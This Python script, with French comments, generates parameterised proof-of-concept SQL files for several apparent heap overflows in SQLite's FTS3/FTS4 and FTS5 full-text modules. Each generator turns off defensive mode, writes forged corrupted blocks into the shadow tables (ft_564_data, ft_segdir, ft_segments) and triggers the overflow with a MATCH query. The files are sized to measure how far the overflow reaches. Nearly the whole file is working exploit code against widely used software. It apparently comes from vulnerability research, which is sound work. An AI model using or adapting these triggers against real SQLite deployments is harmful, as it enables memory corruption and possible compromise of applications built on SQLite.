#!/usr/bin/env python3
"""gen_steer.py <out_dir> [--build]

Genere des variantes « pilotées » des PoC des Issues 2-6 du rapport SQLite
du 01/12/2026 (domaine public ; structure reprise de agents/batch-0112/pocs
et du forum sqlite.org/bugs/info/2026-12-01T10:50:37Z), pour mesurer la
taille réelle du débordement en fonction d'un paramètre.

  issue3_<n>.sql : FTS5 fts5PoslistFilterCallback ; n pages de 4 o (blocs
                   forgés 000000080202018080808002) apres la page 1.
  issue4_<n>.sql : FTS5 fts5PoslistOffsetsCallback (detail=column) ;
                   n repetitions du motif 05 00 01 dans la poslist.
  issue5_<n>.sql : FTS3/4 fts3EvalDeferredPhrase ; n octets 0x02 dans la
                   doclist non differee (bloc 2), nDoclist ajuste.
  issue6a_<n>.sql: FTS3/4 fts3EvalNearTrim / fts3PoslistMerge ; n copies
                   des motifs de colonnes non monotones (a: 7 o, b: 6 o).

Aucun test iPhone (directive d367d03). Labo Linux seulement.
"""
import os
import sys


def varint(v):
    """varint SQLite (groupes de 7 bits, poids fort d'abord ; 0x80 = suite)."""
    groups = []
    while True:
        groups.append(v & 0x7F)
        v >>= 7
        if not v:
            break
    groups.reverse()
    out = bytearray()
    for i, g in enumerate(groups):
        out.append(g | (0x80 if i < len(groups) - 1 else 0))
    return bytes(out)


def varint2(v):
    """varint FTS3/FTS5 32 bits (meme encodage, utilise par le shell)."""
    return varint(v)


BASE = 137438953472  # 0x2000000000 : id FTS5 de base (segid 1, pgno 0)


def issue3(npages):
    """npages = nombre total de pages du segment (>= 2)."""
    npos = 12 + 4 * (npages - 1)
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + varint2(nsz) + b"\x02" * 12
    szleaf = 4 + len(body)
    page1 = szleaf.to_bytes(4, "big") + body + b"\x04"
    assert len(page1) == szleaf + 1
    page = bytes.fromhex("000000080202018080808002")
    sql = [
        ".bail off",
        ".open :memory:",
        ".dbconfig defensive off",
        "CREATE VIRTUAL TABLE ft_564 USING fts5(a, b, c, detail=full);",
        "BEGIN;",
        "INSERT INTO ft_564 VALUES('apple', 'apple', 'apple');",
        "INSERT INTO ft_564 VALUES('apple', 'apple', 'apple');",
        "COMMIT;",
        "UPDATE ft_564_data SET block = X'%s' WHERE id = %d;" % (page1.hex(), BASE + 1),
    ]
    if npages >= 2:
        sql.append("WITH RECURSIVE cnt(x) AS (SELECT 2 UNION ALL SELECT x+1 FROM cnt WHERE x <= %d)" % (npages - 1))
        sql.append("INSERT OR REPLACE INTO ft_564_data(id, block)")
        sql.append("SELECT %d + x, X'%s' FROM cnt;" % (BASE, page.hex()))
    sql.append("SELECT rowid FROM ft_564 WHERE ft_564 MATCH '{a c} : apple';")
    return "\n".join(sql) + "\n"


def issue4(nrep):
    """detail=column ; poslist = nrep x (05 00 01)."""
    poslist = b"\x05\x00\x01" * nrep
    npos = len(poslist)
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + varint2(nsz) + poslist
    szleaf = 4 + len(body)
    block = szleaf.to_bytes(4, "big") + body + b"\x04"
    sql = [
        ".bail off",
        ".open :memory:",
        ".dbconfig defensive off",
        "CREATE VIRTUAL TABLE ft_off USING fts5(a, b, c, d, detail=column);",
        "INSERT INTO ft_off VALUES('apple', 'apple', 'apple', 'apple');",
        "UPDATE ft_off_data SET block = X'%s' WHERE id = %d;" % (block.hex(), BASE + 1),
        "SELECT rowid FROM ft_off WHERE ft_off MATCH '{a d} : apple';",
    ]
    return "\n".join(sql) + "\n"


def issue5(k):
    """k octets 0x02 dans la doclist non differee (bloc 2)."""
    doclist = b"\x01" + b"\x03" + b"\x02" * k + b"\x00"
    ndoc = len(doclist)
    block2 = b"\x00\x04tok2" + varint2(ndoc) + doclist
    block1 = bytes.fromhex("0004746F6B3103010200")
    sql = [
        ".bail off",
        ".open :memory:",
        ".dbconfig defensive off",
        "CREATE VIRTUAL TABLE ft USING fts4(a, b);",
        "INSERT INTO ft(docid, a, b) VALUES(1, 'tok1 tok2', 'x');",
        "DELETE FROM ft_segdir;",
        "DELETE FROM ft_segments;",
        "INSERT INTO ft_segdir(level, idx, start_block, leaves_end_block, end_block, root)",
        "  VALUES(0, 0, 1, 2, 2, X'010104746F6B32');",
        "INSERT INTO ft_segments(blockid, block) VALUES(1, X'%s' || zeroblob(10000));" % block1.hex(),
        "INSERT INTO ft_segments(blockid, block) VALUES(2, X'%s');" % block2.hex(),
        "SELECT docid FROM ft WHERE ft MATCH '\"tok1 tok2\"';",
    ]
    return "\n".join(sql) + "\n"


def issue6a(m):
    """m copies des motifs de colonnes non monotones (a: 7 o, b: 6 o)."""
    pa = bytes.fromhex("01020201010204") * m
    pb = bytes.fromhex("010203010103") * m
    da = b"\x01" + pa
    db = b"\x01" + pb
    root = (b"\x00\x01a" + varint2(len(da) + 1) + da + b"\x00"
            + b"\x00\x01b" + varint2(len(db) + 1) + db + b"\x00")
    sql = [
        ".bail off",
        ".open :memory:",
        ".dbconfig defensive off",
        "CREATE VIRTUAL TABLE ft USING fts4(c0, c1, c2);",
        "INSERT INTO ft(rowid, c0, c1, c2) VALUES(1, 'a', 'b', 'c');",
        "DELETE FROM ft_segdir;",
        "INSERT INTO ft_segdir(level, idx, start_block, leaves_end_block, end_block, root)",
        "  VALUES(0, 0, 0, 0, 0, X'%s');" % root.hex(),
        "SELECT rowid FROM ft WHERE ft MATCH 'a NEAR/5 b';",
    ]
    return "\n".join(sql) + "\n"


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    os.makedirs(out, exist_ok=True)
    made = []
    for n in (13, 60, 120, 251, 252, 1020):
        p = os.path.join(out, "issue3_%d.sql" % n)
        open(p, "w").write(issue3(n)); made.append(os.path.basename(p))
    for n in (9, 60, 160, 338, 340, 1360):
        p = os.path.join(out, "issue4_%d.sql" % n)
        open(p, "w").write(issue4(n)); made.append(os.path.basename(p))
    for k in (63, 100, 126, 127, 200):
        p = os.path.join(out, "issue5_%d.sql" % k)
        open(p, "w").write(issue5(k)); made.append(os.path.basename(p))
    for m in (12, 14, 16, 18, 40):
        p = os.path.join(out, "issue6a_%d.sql" % m)
        open(p, "w").write(issue6a(m)); made.append(os.path.basename(p))
    print("pocs:", " ".join(made))


if __name__ == "__main__":
    main()
